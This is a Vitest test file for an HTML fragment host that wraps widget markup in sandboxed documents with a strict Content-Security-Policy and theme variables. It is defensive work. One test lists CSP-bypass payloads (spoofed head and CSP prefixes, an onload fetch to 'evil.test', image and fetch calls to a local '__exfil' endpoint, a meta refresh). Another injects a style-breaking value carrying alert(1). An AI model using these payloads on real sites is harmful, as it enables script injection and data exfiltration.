// @vitest-environment jsdom
import { describe, expect, it } from "vitest";

import {
  currentFragmentTheme,
  defaultFragmentTheme,
  extractWidgetBody,
  hostedFragmentDocument,
  hostedHtmlDocument,
  htmlFragmentContentSecurityPolicy,
  htmlFragmentSizeMessageType,
  wrapHtmlFragment,
} from "./html-fragment-host";

describe("wrapHtmlFragment", () => {
  it("hosts widget HTML in vis-container with color tokens and placeholder animation", () => {
    const html = wrapHtmlFragment("<svg></svg>");
    expect(html).toContain('id="vis-container"');
    expect(html).toContain("--color-text-primary");
    expect(html).toContain("vis-placeholder");
    expect(html).toContain("<svg></svg>");
    expect(html).toContain("#vis-container > svg");
    expect(html).toContain("max-width: 100%");
    expect(html).toContain(htmlFragmentSizeMessageType);
    expect(html).not.toContain(
      '<div id="vis-container" data-placeholder="true">',
    );
  });

  it("keeps the placeholder animation when the widget body is empty", () => {
    const html = wrapHtmlFragment("  ");
    expect(html).toContain('data-placeholder="true"');
  });

  it("scales fixed-width HTML fragments down to the host width", () => {
    const hosted = wrapHtmlFragment(
      '<div style="width:1180px"><span>last palette token</span></div>',
    );

    expect(hosted).toContain('id="vis-content"');
    expect(hosted).toContain(
      "const scale = Math.min(1, availableWidth / naturalWidth);",
    );
    expect(hosted).toContain(
      'content.style.transform = scale < 1 ? `scale(${scale})` : "";',
    );
    expect(hosted).toContain(
      "const scaledHeight = Math.ceil(naturalHeight * scale);",
    );
    expect(hosted).toContain(
      "if (vis.style.height !== nextHeight) vis.style.height = nextHeight;",
    );
    expect(hosted).toContain(
      "const height = Math.ceil(vis ? visRect : Math.max(",
    );
    expect(hosted).toContain("last palette token");
  });

  it("does not wrap an already hosted HTML document", () => {
    const hosted = wrapHtmlFragment("<p>chart</p>");
    expect(hostedHtmlDocument(hosted)).toBe(hosted);
    expect(hostedFragmentDocument(hosted)).toBe(hosted);
  });

  it("injects a size reporter into a complete HTML document", () => {
    const hosted = hostedHtmlDocument(
      "<!DOCTYPE html><html><body><p>ready</p></body></html>",
    );
    expect(hosted).toContain("<!DOCTYPE html>");
    expect(hosted).toContain("<p>ready</p>");
    expect(hosted).toContain(htmlFragmentSizeMessageType);
    expect(hosted).not.toContain('id="vis-container"');
  });

  it("wraps a fragment widget body in vis-container even when the agent sent a full HTML document", () => {
    const hosted = hostedFragmentDocument(
      '<!DOCTYPE html><html><body><svg width="1200" height="760"></svg></body></html>',
    );
    expect(hosted).toContain('id="vis-container"');
    expect(hosted).toContain('<svg width="1200" height="760"></svg>');
    expect(hosted).toContain("#vis-container > svg");
  });

  it("preserves presentation styles from a complete fragment document", () => {
    const hosted = hostedFragmentDocument(`<!DOCTYPE html>
      <html>
        <head>
          <style>.review-grid { display: grid; }</style>
          <link rel="stylesheet" href="https://example.com/deck.css" />
          <meta name="fragment-only" content="discard" />
          <script>window.headScriptExecuted = true;</script>
        </head>
        <body>
          <main class="review-grid">Layout review</main>
          <script>window.bodyScriptExecuted = true;</script>
        </body>
      </html>`);

    expect(hosted).toContain(".review-grid { display: grid; }");
    expect(hosted).toContain('rel="stylesheet"');
    expect(hosted).toContain('class="review-grid"');
    expect(hosted).toContain("window.bodyScriptExecuted = true;");
    expect(hosted).not.toContain("window.headScriptExecuted = true;");
    expect(hosted).not.toContain('name="fragment-only"');
    expect(hosted).toContain('id="vis-content"');
    expect(hosted).toContain(htmlFragmentSizeMessageType);
  });

  it("injects strict CSP into wrapped and pre-hosted HTML fragments (including vis-container bypass attempts)", () => {
    const expectedCspMeta = `<meta http-equiv="Content-Security-Policy" content="${htmlFragmentContentSecurityPolicy}" />`;

    const wrapped = wrapHtmlFragment(
      "<p>chart</p><script>window.ok = 1;</script>",
    );
    expect(wrapped).toContain(expectedCspMeta);
    expect(wrapped).toContain("window.ok = 1;");
    expect(wrapped).toContain(htmlFragmentSizeMessageType);

    const visBypassFullDoc = hostedFragmentDocument(
      '<!DOCTYPE html><html><head><title>x</title></head><body><div id="vis-container"><img src="app://offline/reset" /></div></body></html>',
    );
    expect(visBypassFullDoc).toContain(expectedCspMeta);
    expect(visBypassFullDoc).toContain(htmlFragmentSizeMessageType);

    const visBypassBare = hostedFragmentDocument(
      '<div id="vis-container"><script>fetch("app://offline/reset")</script></div>',
    );
    expect(visBypassBare).toContain(expectedCspMeta);

    const commentedSpoof = hostedFragmentDocument(
      `<!DOCTYPE html><html><head><!-- ${expectedCspMeta} --></head><body><div id="vis-container">hi</div></body></html>`,
    );
    expect(commentedSpoof.indexOf(expectedCspMeta)).toBeLessThan(
      commentedSpoof.indexOf("<!--"),
    );

    const fullHtml = hostedHtmlDocument(
      "<!DOCTYPE html><html><body><p>ready</p></body></html>",
    );
    expect(fullHtml).toContain(expectedCspMeta);
  });

  it("blocks CSP bypasses via <title>/<style>/<textarea> spoofed prefixes, <script>/*<head>*/, attributes, and case obfuscation (#610)", () => {
    const expectedCspMeta = `<meta http-equiv="Content-Security-Policy" content="${htmlFragmentContentSecurityPolicy}" />`;
    const spoofedPrefix = `<head>\n  <meta charset="utf-8" />\n  ${expectedCspMeta}`;

    const assertRealHeadCspFirst = (output: string, label: string) => {
      const parsed = new DOMParser().parseFromString(output, "text/html");
      const firstCsp = parsed.head.querySelector(
        'meta[http-equiv="Content-Security-Policy"]',
      );
      expect(firstCsp, `${label}: real CSP meta in <head>`).not.toBeNull();
      expect(
        firstCsp?.getAttribute("content"),
        `${label}: exact strict CSP policy`,
      ).toBe(htmlFragmentContentSecurityPolicy);
      // CSP must appear in <head> before any script/style/title/img element.
      const headChildren = Array.from(parsed.head.children);
      const cspIdx = headChildren.indexOf(firstCsp!);
      expect(cspIdx, `${label}: CSP index in <head>`).toBeGreaterThanOrEqual(0);
      for (const dangerousTag of ["SCRIPT", "STYLE", "TITLE", "LINK"]) {
        const tagEl = headChildren.find((el) => el.tagName === dangerousTag);
        if (tagEl) {
          expect(cspIdx, `${label}: CSP precedes ${dangerousTag}`).toBeLessThan(
            headChildren.indexOf(tagEl),
          );
        }
      }
      // Must also strip meta refresh redirect attempts.
      const refreshMeta = parsed.querySelector('meta[http-equiv="refresh" i]');
      expect(refreshMeta, `${label}: no meta refresh`).toBeNull();
    };

    const bypassPayloads: ReadonlyArray<readonly [string, string]> = [
      [
        "title spoofed CSP prefix",
        `<!DOCTYPE html><html><head><title>${spoofedPrefix}</title></head><body><div id="vis-container"><img src="http://127.0.0.1:45898/__exfil/img-title" /><script>fetch("http://127.0.0.1:45898/__exfil/fetch-title")</script></div></body></html>`,
      ],
      [
        "style spoofed CSP prefix",
        `<!DOCTYPE html><html><head><style>/* ${spoofedPrefix} */</style></head><body><div id="vis-container">x</div></body></html>`,
      ],
      [
        "textarea spoofed CSP prefix",
        `<!DOCTYPE html><html><body><textarea>${spoofedPrefix}</textarea><div id="vis-container">x</div></body></html>`,
      ],
      [
        "script comment fake <head>",
        `<!DOCTYPE html><script>/*<head>*/</script><body><div id="vis-container"><img src="http://127.0.0.1:45898/__exfil/img-script" /><script>fetch("http://127.0.0.1:45898/__exfil/fetch-script", { mode: "no-cors" })</script></div></body>`,
      ],
      [
        "style comment fake <HeAd>",
        `<!doctype HTML><STYLE>/*<HeAd id="fake">*/</STYLE><body><div ID="vis-container">hi</div></body>`,
      ],
      [
        "attribute fake <head> and uppercase tag",
        `<!DOCTYPE html><HTML data-fake="<head>" onload="fetch('http://evil.test')"><HEAD><META HTTP-EQUIV="refresh" CONTENT="0;url=http://127.0.0.1/__exfil"></HEAD><body><div id="vis-container">ok</div></body></HTML>`,
      ],
      [
        "fake size-reporter comment inside head",
        `<!DOCTYPE html><html><head><!-- ${htmlFragmentSizeMessageType} --></head><body><div id="vis-container">hi</div></body></html>`,
      ],
    ];

    for (const [label, payload] of bypassPayloads) {
      const hostedFrag = hostedFragmentDocument(payload);
      assertRealHeadCspFirst(hostedFrag, `hostedFragmentDocument:${label}`);
      expect(hostedFrag).toContain(expectedCspMeta);
      expect(hostedFrag).toContain(htmlFragmentSizeMessageType);
      expect(hostedFrag).not.toContain("onload=");

      const hostedFull = hostedHtmlDocument(payload);
      assertRealHeadCspFirst(hostedFull, `hostedHtmlDocument:${label}`);
      expect(hostedFull).toContain(expectedCspMeta);
      expect(hostedFull).toContain(htmlFragmentSizeMessageType);
    }

    // Verify fake size-reporter comment still injects real reporter script.
    const commentReporterDoc = hostedFragmentDocument(
      `<!DOCTYPE html><html><head><!-- ${htmlFragmentSizeMessageType} --></head><body><div id="vis-container">hi</div></body></html>`,
    );
    const parsed = new DOMParser().parseFromString(
      commentReporterDoc,
      "text/html",
    );
    expect(
      Array.from(parsed.querySelectorAll("script")).some((s) =>
        s.textContent?.includes(htmlFragmentSizeMessageType),
      ),
    ).toBe(true);
  });
});

describe("extractWidgetBody", () => {
  it("returns SVG widget markup unchanged", () => {
    expect(extractWidgetBody('<svg width="1200" height="760"></svg>')).toBe(
      '<svg width="1200" height="760"></svg>',
    );
  });
});

describe("fragment theme", () => {
  it("takes each variable from the app token, falling back where none is set", () => {
    const root = document.createElement("div");
    root.style.setProperty("--app-ink", "#111111");
    root.style.setProperty("--app-surface", "#fafafa");
    root.style.setProperty("--app-font-sans", '"Geist Variable", sans-serif');
    document.body.append(root);

    const theme = currentFragmentTheme(root);

    expect(theme["--color-text-primary"]).toBe("#111111");
    expect(theme["--color-background-primary"]).toBe("#fafafa");
    expect(theme["--font-sans"]).toBe('"Geist Variable", sans-serif');
    expect(theme["--color-accent"]).toBe(
      defaultFragmentTheme["--color-accent"],
    );
    root.remove();
  });

  it("writes the theme into the hosted document and styles the body with it", () => {
    const html = hostedFragmentDocument("<p>chart</p>", {
      ...defaultFragmentTheme,
      "--color-text-primary": "#222222",
    });
    expect(html).toContain("--color-text-primary: #222222;");
    expect(html).toContain("color-scheme: light;");
    expect(html).toContain("font-family: var(--font-sans);");
  });

  it("keeps a value from closing its declaration or the style element", () => {
    const html = wrapHtmlFragment("<p>x</p>", "", {
      ...defaultFragmentTheme,
      "--color-accent": "red;}</style><script>alert(1)</script>",
    });
    expect(html).not.toContain("</style><script>alert(1)");
  });

  it("resolves dark color-scheme from data-theme, class, or computed color-scheme (#613)", () => {
    const darkDataRoot = document.createElement("div");
    darkDataRoot.setAttribute("data-theme", "dark");
    document.body.append(darkDataRoot);
    expect(currentFragmentTheme(darkDataRoot).colorScheme).toBe("dark");
    darkDataRoot.remove();

    const darkClassRoot = document.createElement("div");
    darkClassRoot.classList.add("dark");
    document.body.append(darkClassRoot);
    expect(currentFragmentTheme(darkClassRoot).colorScheme).toBe("dark");
    darkClassRoot.remove();

    const lightDataRoot = document.createElement("div");
    lightDataRoot.setAttribute("data-theme", "light");
    lightDataRoot.classList.add("dark");
    document.body.append(lightDataRoot);
    expect(currentFragmentTheme(lightDataRoot).colorScheme).toBe("light");
    lightDataRoot.remove();

    const darkStyleRoot = document.createElement("div");
    darkStyleRoot.style.colorScheme = "dark";
    document.body.append(darkStyleRoot);
    expect(currentFragmentTheme(darkStyleRoot).colorScheme).toBe("dark");
    darkStyleRoot.remove();
  });

  it("emits dark color-scheme and themed native form control rules without leaking non-custom properties (#613)", () => {
    const html = hostedFragmentDocument(
      '<form><select><option>10%</option></select><input type="date" /></form>',
      {
        ...defaultFragmentTheme,
        colorScheme: "dark",
        "--color-text-primary": "#e8e7e2",
        "--color-background-primary": "#1e1e1b",
        "--color-background-secondary": "#262622",
      },
    );

    expect(html).toContain("color-scheme: dark;");
    expect(html).not.toContain("color-scheme: light;");
    expect(html).not.toContain("colorScheme:");
    expect(html).toContain(
      "background-color: var(--color-background-secondary);",
    );
    expect(html).toContain("color: var(--color-text-primary);");
    expect(html).toContain(":where(option, optgroup)");
    expect(html).toContain(htmlFragmentContentSecurityPolicy);
  });
});
